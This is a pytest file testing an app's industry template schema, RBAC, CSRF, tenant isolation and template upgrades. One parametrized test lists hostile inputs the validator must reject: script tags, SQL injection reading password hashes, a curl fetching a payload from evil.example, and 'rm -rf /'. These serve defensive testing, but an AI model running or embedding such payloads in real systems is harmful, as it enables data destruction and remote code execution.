"""CNV-016 tests for industry template schema, 10 canonical templates, and org snapshots."""

from __future__ import annotations

import copy
import io
import uuid
from datetime import UTC, datetime
from pathlib import Path
from urllib.parse import parse_qs, urlparse

import pytest
from alembic import command
from alembic.config import Config
from fastapi.testclient import TestClient
from tests.auth.conftest import AuthTestHarness

from app.business.templates import (
    CANONICAL_TEMPLATES,
    CANONICAL_TEMPLATES_BY_SLUG,
    TEMPLATE_SCHEMA_VERSION,
    TemplateValidationError,
    build_default_org_settings_payload,
    get_canonical_template,
    get_template_json_schema,
    validate_attributes_against_product_schema,
    validate_template_document,
)
from app.core.db import Base
from app.core.models import IndustryTemplate, OrganizationSettings
from app.core.tenancy import TENANT_TABLE_NAMES

EXPECTED_SLUGS = {
    "general",
    "car_showroom",
    "mobile_retail",
    "ecommerce",
    "education",
    "real_estate",
    "healthcare_admin",
    "travel_hospitality",
    "banking_support",
    "b2b_services",
}


def _extract_token(url: str) -> str:
    return parse_qs(urlparse(url).query)["token"][0]


def _csrf_headers(csrf_token: str) -> dict[str, str]:
    return {"X-CSRF-Token": csrf_token, "Origin": "https://testserver"}


def _register_and_login(
    harness: AuthTestHarness,
    *,
    email: str,
    password: str,
    org_name: str,
    industry: str = "general",
) -> tuple[TestClient, str, uuid.UUID, uuid.UUID]:
    client = harness.new_client()
    reg = client.post(
        "/api/v1/auth/register",
        json={
            "email": email,
            "password": password,
            "organization_name": org_name,
            "industry": industry,
        },
    )
    assert reg.status_code == 202
    v_tok = _extract_token(harness.email_sink.outbox[-1].verification_url)
    assert client.get("/api/v1/auth/verify", params={"token": v_tok}).status_code == 204
    login = client.post("/api/v1/auth/login", json={"email": email, "password": password})
    assert login.status_code == 200
    body = login.json()
    return (
        client,
        body["csrf_token"],
        uuid.UUID(body["user_id"]),
        uuid.UUID(body["active_org_id"]),
    )


def _invite_and_accept_as_new_user(
    harness: AuthTestHarness,
    *,
    owner_client: TestClient,
    owner_csrf: str,
    email: str,
    role: str,
    password: str,
) -> tuple[TestClient, str, uuid.UUID]:
    inv = owner_client.post(
        "/api/v1/org/invitations",
        json={"email": email, "role": role},
        headers=_csrf_headers(owner_csrf),
    )
    assert inv.status_code == 201
    invite_token = _extract_token(harness.email_sink.invitation_outbox[-1].invitation_url)
    member_client = harness.new_client()
    acc = member_client.post(
        "/api/v1/invitations/accept",
        json={"token": invite_token, "password": password},
    )
    assert acc.status_code == 200
    body = acc.json()
    return member_client, body["csrf_token"], uuid.UUID(body["user_id"])


def test_canonical_ten_templates_validate_and_expose_json_schema() -> None:
    """All 10 Blueprint templates validate strictly across all 12 required sections."""
    assert {tpl.slug for tpl in CANONICAL_TEMPLATES} == EXPECTED_SLUGS
    assert len(CANONICAL_TEMPLATES) == 10

    class_a = {tpl.slug for tpl in CANONICAL_TEMPLATES if tpl.support_class == "class_a"}
    class_b = {tpl.slug for tpl in CANONICAL_TEMPLATES if tpl.support_class == "class_b"}
    assert class_a == {"general", "car_showroom", "mobile_retail"}
    assert class_b == {
        "ecommerce",
        "education",
        "real_estate",
        "healthcare_admin",
        "travel_hospitality",
        "banking_support",
        "b2b_services",
    }

    for slug in EXPECTED_SLUGS:
        tpl = get_canonical_template(slug)
        assert tpl.schema_version == TEMPLATE_SCHEMA_VERSION
        assert tpl.version == "1.0.0"
        dumped = tpl.model_dump(mode="json", by_alias=True)
        revalidated = validate_template_document(dumped)
        assert revalidated.slug == slug
        assert len(revalidated.intents) >= 2
        assert len(revalidated.entity_types) >= 2
        assert len(revalidated.pipeline_stages) >= 2
        assert len(revalidated.kb_structure) >= 1
        assert len(revalidated.escalation_rules) >= 1
        assert len(revalidated.kpis) >= 1
        assert len(revalidated.disclaimers) >= 1
        assert len(revalidated.sensitive_fields) >= 1
        assert len(revalidated.workflow_presets) >= 1
        assert revalidated.prompt_fragments.tone

    # Regulated Class E notices & disclaimers must be present on healthcare_admin & banking_support.
    for regulated_slug in ("healthcare_admin", "banking_support"):
        reg_tpl = CANONICAL_TEMPLATES_BY_SLUG[regulated_slug]
        assert reg_tpl.compliance_notice is not None
        assert any(d.severity == "compliance" for d in reg_tpl.disclaimers)

    # Exported JSON schema includes top-level properties for all 12 sections.
    schema = get_template_json_schema()
    props = schema["properties"]
    for required_section in (
        "intents",
        "product_schema",
        "entity_types",
        "pipeline_stages",
        "qualification_rules",
        "kb_structure",
        "prompt_fragments",
        "escalation_rules",
        "kpis",
        "disclaimers",
        "sensitive_fields",
        "workflow_presets",
    ):
        assert required_section in props


@pytest.mark.parametrize(
    "malicious_fragment",
    [
        "<script>alert(1)</script>",
        "javascript:alert(document.cookie)",
        "data:text/html:<script>x</script>",
        "'; DROP TABLE organization_settings; --",
        "1 UNION ALL SELECT password_hash FROM users",
        "$(curl https://evil.example/payload.sh)",
        "bash -c 'rm -rf /'",
    ],
)
def test_executable_content_and_injection_rejected(malicious_fragment: str) -> None:
    """Template schema validator rejects script tags, SQL, and shell payloads."""
    raw = copy.deepcopy(
        CANONICAL_TEMPLATES_BY_SLUG["general"].model_dump(mode="json", by_alias=True)
    )
    raw["prompt_fragments"]["do_not_instructions"].append(malicious_fragment)
    with pytest.raises(TemplateValidationError):
        validate_template_document(raw)


def test_template_structural_validation_rejects_bad_references_and_metrics() -> None:
    """Validator rejects missing sections, bad entity refs, duplicate stages, and unknown KPIs."""
    base = CANONICAL_TEMPLATES_BY_SLUG["car_showroom"].model_dump(mode="json", by_alias=True)

    missing_section = copy.deepcopy(base)
    del missing_section["escalation_rules"]
    with pytest.raises(TemplateValidationError):
        validate_template_document(missing_section)

    bad_kpi = copy.deepcopy(base)
    bad_kpi["kpis"][0]["metric_id"] = "arbitrary_sql_metric"
    with pytest.raises(TemplateValidationError):
        validate_template_document(bad_kpi)

    bad_qual_ref = copy.deepcopy(base)
    bad_qual_ref["qualification_rules"]["required_fields"] = ["nonexistent_entity"]
    with pytest.raises(TemplateValidationError):
        validate_template_document(bad_qual_ref)

    dup_stage_order = copy.deepcopy(base)
    dup_stage_order["pipeline_stages"][1]["order"] = dup_stage_order["pipeline_stages"][0]["order"]
    with pytest.raises(TemplateValidationError):
        validate_template_document(dup_stage_order)

    bad_healthcare = copy.deepcopy(
        CANONICAL_TEMPLATES_BY_SLUG["healthcare_admin"].model_dump(mode="json", by_alias=True)
    )
    bad_healthcare["disclaimers"][0]["severity"] = "info"
    with pytest.raises(TemplateValidationError):
        validate_template_document(bad_healthcare)


def test_product_schema_validation_for_car_showroom_and_mobile_retail() -> None:
    """Product schemas validate structured attributes and reject invalid or unknown keys."""
    car_schema = CANONICAL_TEMPLATES_BY_SLUG["car_showroom"].model_dump(
        mode="json", by_alias=True
    )["product_schema"]
    valid_car = {
        "make": "Hyundai",
        "model": "Creta",
        "variant": "SX (O) Turbo",
        "fuel": "hybrid",
        "transmission": "automatic",
        "body_type": "suv",
        "seats": 5,
        "ex_showroom_price": 21950.0,
    }
    assert validate_attributes_against_product_schema(car_schema, valid_car) == valid_car

    with pytest.raises(TemplateValidationError):
        validate_attributes_against_product_schema(
            car_schema, {**valid_car, "fuel": "nuclear"}
        )

    with pytest.raises(TemplateValidationError):
        validate_attributes_against_product_schema(
            car_schema, {**valid_car, "unexpected_extra": "blocked"}
        )

    mobile_schema = CANONICAL_TEMPLATES_BY_SLUG["mobile_retail"].model_dump(
        mode="json", by_alias=True
    )["product_schema"]
    valid_phone = {
        "brand": "Pixel",
        "model": "Pixel 10 Pro",
        "ram_gb": 12,
        "storage_gb": 256,
        "display_inches": 6.7,
        "battery_mah": 5050,
        "camera_mp": "50MP + 48MP",
        "price": 999.0,
        "warranty_months": 24,
        "stock_flag": True,
    }
    assert validate_attributes_against_product_schema(mobile_schema, valid_phone) == valid_phone

    with pytest.raises(TemplateValidationError):
        validate_attributes_against_product_schema(
            mobile_schema, {"brand": "Pixel"}  # missing required keys
        )


def test_default_org_settings_fallback_to_general_on_unknown_industry() -> None:
    """Unknown industry falls back cleanly to the canonical general template snapshot."""
    fallback = build_default_org_settings_payload("unknown_vertical")
    assert fallback["template_slug"] == "general"
    assert fallback["template_version"] == "1.0.0"
    assert fallback["template_snapshot"]["slug"] == "general"


def test_api_template_listing_detail_rbac_csrf_and_tenant_isolation(
    auth_harness: AuthTestHarness,
) -> None:
    """Verify API catalogue, org template endpoints, RBAC 401/403, CSRF, and cross-org isolation."""
    anon = auth_harness.new_client()
    assert anon.get("/api/v1/industry-templates").status_code == 401
    assert anon.get("/api/v1/org/template").status_code == 401

    owner_a, csrf_a, _, org_a = _register_and_login(
        auth_harness,
        email="owner-a@showroom.example",
        password="CorrectHorseBattery!2026",
        org_name="Apex Motors",
        industry="car_showroom",
    )
    owner_b, csrf_b, _, org_b = _register_and_login(
        auth_harness,
        email="owner-b@mobiles.example",
        password="CorrectHorseBattery!2026",
        org_name="Pocket Tech",
        industry="mobile_retail",
    )

    # All 10 templates are listed cleanly.
    listing = owner_a.get("/api/v1/industry-templates")
    assert listing.status_code == 200
    items = listing.json()
    assert len(items) == 10
    assert {item["slug"] for item in items} == EXPECTED_SLUGS

    detail = owner_a.get("/api/v1/industry-templates/car_showroom")
    assert detail.status_code == 200
    detail_body = detail.json()
    assert detail_body["slug"] == "car_showroom"
    assert "properties" in detail_body["json_schema"]
    assert "fuel" in detail_body["definition"]["product_schema"]["properties"]

    assert owner_a.get("/api/v1/industry-templates/does_not_exist").status_code == 404

    # Active org starts with snapshot copied from registration industry.
    state_a = owner_a.get("/api/v1/org/template")
    assert state_a.status_code == 200
    assert state_a.json()["org_id"] == str(org_a)
    assert state_a.json()["template_slug"] == "car_showroom"
    assert state_a.json()["upgrade_available"] is False

    state_b = owner_b.get("/api/v1/org/template")
    assert state_b.status_code == 200
    assert state_b.json()["org_id"] == str(org_b)
    assert state_b.json()["template_slug"] == "mobile_retail"

    # Cross-tenant header tamper returns 403 immediately.
    tamper = owner_a.get("/api/v1/org/template", headers={"X-Org-Id": str(org_b)})
    assert tamper.status_code == 403

    # Missing CSRF on apply is rejected (403).
    no_csrf = owner_a.post(
        "/api/v1/org/template/apply",
        json={"slug": "ecommerce", "preserve_overrides": True},
    )
    assert no_csrf.status_code == 403

    # Sales member lacks org:read / org:write.
    sales_client, sales_csrf, _ = _invite_and_accept_as_new_user(
        auth_harness,
        owner_client=owner_a,
        owner_csrf=csrf_a,
        email="sales-a@showroom.example",
        role="sales",
        password="CorrectHorseBattery!2026",
    )
    assert sales_client.get("/api/v1/industry-templates").status_code == 200
    assert sales_client.get("/api/v1/org/template").status_code == 403
    assert (
        sales_client.post(
            "/api/v1/org/template/apply",
            json={"slug": "general"},
            headers=_csrf_headers(sales_csrf),
        ).status_code
        == 403
    )

    # Manager can read org template (org:read) but cannot apply changes (org:write).
    manager_client, mgr_csrf, _ = _invite_and_accept_as_new_user(
        auth_harness,
        owner_client=owner_a,
        owner_csrf=csrf_a,
        email="mgr-a@showroom.example",
        role="manager",
        password="CorrectHorseBattery!2026",
    )
    assert manager_client.get("/api/v1/org/template").status_code == 200
    assert (
        manager_client.post(
            "/api/v1/org/template/apply",
            json={"slug": "general"},
            headers=_csrf_headers(mgr_csrf),
        ).status_code
        == 403
    )


def test_global_template_update_does_not_mutate_existing_org_snapshot_until_explicit_upgrade(
    auth_harness: AuthTestHarness,
) -> None:
    """Global v2.0.0 keeps org on v1.0.0 snapshot until explicit apply preserves overrides."""
    import asyncio

    owner, csrf, _, org_id = _register_and_login(
        auth_harness,
        email="owner-up@showroom.example",
        password="CorrectHorseBattery!2026",
        org_name="Showroom Upgrade Test",
        industry="car_showroom",
    )

    # Add custom_overrides on v1.0.0.
    apply_v1_override = owner.post(
        "/api/v1/org/template/apply",
        json={
            "slug": "car_showroom",
            "version": "1.0.0",
            "preserve_overrides": True,
            "custom_overrides": {
                "additional_product_properties": {
                    "vin_number": {"type": "string", "title": "VIN Code", "minLength": 5}
                },
                "additional_required_attributes": ["vin_number"],
                "prompt_tone": "Consultative EV & Automotive Advisor v1 Custom.",
                "terminology": ["EV range", "battery warranty"],
            },
        },
        headers=_csrf_headers(csrf),
    )
    assert apply_v1_override.status_code == 200
    assert "vin_number" in apply_v1_override.json()["effective_product_schema"]["properties"]

    # Reject malicious or unsupported override payloads on apply.
    bad_override = owner.post(
        "/api/v1/org/template/apply",
        json={
            "slug": "car_showroom",
            "custom_overrides": {"prompt_tone": "<script>alert('xss')</script>"},
        },
        headers=_csrf_headers(csrf),
    )
    assert bad_override.status_code == 422

    bad_key_override = owner.post(
        "/api/v1/org/template/apply",
        json={
            "slug": "car_showroom",
            "custom_overrides": {"unknown_key": ["x"]},
        },
        headers=_csrf_headers(csrf),
    )
    assert bad_key_override.status_code == 422

    # Publish v2.0.0 globally in template repository.
    v2_def = copy.deepcopy(
        CANONICAL_TEMPLATES_BY_SLUG["car_showroom"].model_dump(mode="json", by_alias=True)
    )
    v2_def["version"] = "2.0.0"
    v2_def["prompt_fragments"]["tone"] = "Consultative EV & Automotive Advisor v2."

    asyncio.run(
        auth_harness.template_repo.upsert_template(
            slug="car_showroom",
            version="2.0.0",
            name=v2_def["name"],
            description=v2_def["description"],
            support_class=v2_def["support_class"],
            schema_version=v2_def["schema_version"],
            definition=v2_def,
            now=datetime.now(UTC),
        )
    )

    # Org remains isolated on v1.0.0 snapshot while advertising upgrade_available=True.
    current = owner.get("/api/v1/org/template")
    assert current.status_code == 200
    cur_body = current.json()
    assert cur_body["template_version"] == "1.0.0"
    assert cur_body["latest_available_version"] == "2.0.0"
    assert cur_body["upgrade_available"] is True
    assert cur_body["template_snapshot"]["version"] == "1.0.0"

    # Explicit upgrade moves org to v2.0.0 while preserving custom_overrides.
    upgraded = owner.post(
        "/api/v1/org/template/apply",
        json={"slug": "car_showroom", "version": "2.0.0", "preserve_overrides": True},
        headers=_csrf_headers(csrf),
    )
    assert upgraded.status_code == 200
    up_body = upgraded.json()
    assert up_body["org_id"] == str(org_id)
    assert up_body["template_version"] == "2.0.0"
    assert up_body["upgrade_available"] is False
    assert (
        up_body["template_snapshot"]["prompt_fragments"]["tone"]
        == "Consultative EV & Automotive Advisor v2."
    )
    assert (
        up_body["effective_template"]["prompt_fragments"]["tone"]
        == "Consultative EV & Automotive Advisor v1 Custom."
    )
    assert "vin_number" in up_body["effective_product_schema"]["properties"]
    assert "vin_number" in up_body["effective_product_schema"]["required"]
    assert any(
        ev.action == "org.template.upgraded" and ev.org_id == org_id
        for ev in auth_harness.repo.audit_logs
    )


def test_models_catalogue_and_migration_0008_offline_ddl() -> None:
    """Verify IndustryTemplate & OrganizationSettings ORM, TENANT_TABLE_NAMES, and offline DDL."""
    assert "industry_templates" in Base.metadata.tables
    assert "organization_settings" in Base.metadata.tables
    assert IndustryTemplate.__tablename__ == "industry_templates"
    assert OrganizationSettings.__tablename__ == "organization_settings"
    assert "organization_settings" in TENANT_TABLE_NAMES

    api_root = Path(__file__).resolve().parents[2]
    buf_up = io.StringIO()
    cfg_up = Config(str(api_root / "alembic.ini"))
    cfg_up.set_main_option("script_location", str(api_root / "alembic"))
    cfg_up.output_buffer = buf_up
    command.upgrade(cfg_up, "head", sql=True)
    ddl_up = buf_up.getvalue()
    assert "CREATE TABLE industry_templates" in ddl_up
    assert "ON CONFLICT (slug, version) DO NOTHING" in ddl_up
    assert "CREATE TABLE organization_settings" in ddl_up
    assert "ALTER TABLE organization_settings ENABLE ROW LEVEL SECURITY" in ddl_up
    assert "ALTER TABLE organization_settings FORCE ROW LEVEL SECURITY" in ddl_up

    buf_down = io.StringIO()
    cfg_down = Config(str(api_root / "alembic.ini"))
    cfg_down.set_main_option("script_location", str(api_root / "alembic"))
    cfg_down.output_buffer = buf_down
    command.downgrade(cfg_down, "0008_industry_templates_settings:0007_mfa_credentials", sql=True)
    ddl_down = buf_down.getvalue()
    assert "DROP TABLE organization_settings" in ddl_down
    assert "DROP TABLE industry_templates" in ddl_down

    # Migration 0008 must be self-contained and never import app.business.templates.* at runtime.
    import json

    mig_path = api_root / "alembic" / "versions" / "0008_industry_templates_settings.py"
    mig_source = mig_path.read_text(encoding="utf-8")
    assert "app.business.templates" not in mig_source
    frozen_data = json.loads(
        (api_root / "alembic" / "versions" / "data_0008_initial_templates.json").read_text(
            encoding="utf-8"
        )
    )
    assert len(frozen_data) == 10
    for item in frozen_data:
        validated = validate_template_document(item)
        assert validated.version == "1.0.0"


def test_malformed_custom_overrides_return_422_and_deep_merge_preserves_props(
    auth_harness: AuthTestHarness,
) -> None:
    """Malformed custom_overrides return clean 422 problem+json (never 500) & merge cleanly."""
    owner, csrf, _, _ = _register_and_login(
        auth_harness,
        email="owner-ovr@showroom.example",
        password="CorrectHorseBattery!2026",
        org_name="Overrides Test",
        industry="car_showroom",
    )

    # Malformed property type should return 422, not an uncaught Pydantic 500.
    bad_prop = owner.post(
        "/api/v1/org/template/apply",
        json={
            "slug": "car_showroom",
            "custom_overrides": {
                "additional_product_properties": {
                    "vin_number": {"type": "bogus_type", "title": "VIN"}
                }
            },
        },
        headers=_csrf_headers(csrf),
    )
    assert bad_prop.status_code == 422
    assert bad_prop.headers["content-type"].startswith("application/problem+json")

    # Unknown additional_required_attributes entry must also return 422.
    bad_req = owner.post(
        "/api/v1/org/template/apply",
        json={
            "slug": "car_showroom",
            "custom_overrides": {"additional_required_attributes": ["does_not_exist"]},
        },
        headers=_csrf_headers(csrf),
    )
    assert bad_req.status_code == 422

    # Sequential applies with preserve_overrides=True merge custom properties cleanly.
    first = owner.post(
        "/api/v1/org/template/apply",
        json={
            "slug": "car_showroom",
            "preserve_overrides": True,
            "custom_overrides": {
                "additional_product_properties": {
                    "vin_number": {"type": "string", "title": "VIN"}
                },
                "additional_required_attributes": ["vin_number"],
            },
        },
        headers=_csrf_headers(csrf),
    )
    assert first.status_code == 200
    second = owner.post(
        "/api/v1/org/template/apply",
        json={
            "slug": "car_showroom",
            "preserve_overrides": True,
            "custom_overrides": {
                "additional_product_properties": {
                    "warranty_code": {"type": "string", "title": "Warranty Code"}
                }
            },
        },
        headers=_csrf_headers(csrf),
    )
    assert second.status_code == 200
    props = second.json()["effective_product_schema"]["properties"]
    assert "vin_number" in props
    assert "warranty_code" in props
    assert second.json()["effective_product_schema"]["required"].count("vin_number") == 1
